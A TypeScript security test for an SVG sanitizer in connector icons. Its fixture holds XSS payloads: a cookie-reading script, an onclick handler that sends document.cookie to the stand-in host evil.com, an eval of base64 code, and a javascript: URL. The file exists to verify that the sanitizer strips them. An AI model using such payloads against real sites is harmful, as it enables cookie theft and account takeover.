/**
 * Security tests for SVG sanitization in connector icons.
 *
 * These tests ensure that malicious SVG content is properly stripped
 * when connector icons are rendered, preventing XSS attacks.
 *
 * NOTE: This file intentionally contains malicious payloads (javascript: URLs,
 * XSS vectors) to verify they are properly sanitized. These are test fixtures,
 * not executable code.
 */
/* oxlint-disable sonarjs/code-eval -- Security test file: malicious payloads are test fixtures */
import { describe, expect, it } from "vite-plus/test";
import { sanitizeSvg } from "./svg-sanitization";

describe("SVG Sanitization Security", () => {
  describe("sanitizeSvg", () => {
    it("should handle complex nested malicious content", () => {
      const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg">
        <defs>
          <script>window.stolen = document.cookie</script>
        </defs>
        <g onclick="fetch('evil.com?c='+document.cookie)">
          <path d="M12 2" onload="eval(atob('YWxlcnQoJ1hTUycp'))"/>
          <animate attributeName="href" values="javascript:alert(1)"/>
        </g>
      </svg>`;

      const result = sanitizeSvg(maliciousSvg);

      expect(result).not.toContain("<script");
      expect(result).not.toContain("onclick");
      expect(result).not.toContain("onload");
      expect(result).not.toContain("javascript:");
      expect(result).not.toContain("fetch");
      expect(result).not.toContain("eval");
      expect(result).toContain("<path");
      expect(result).toContain("<g");
      expect(result).toContain("<defs");
    });
  });
});
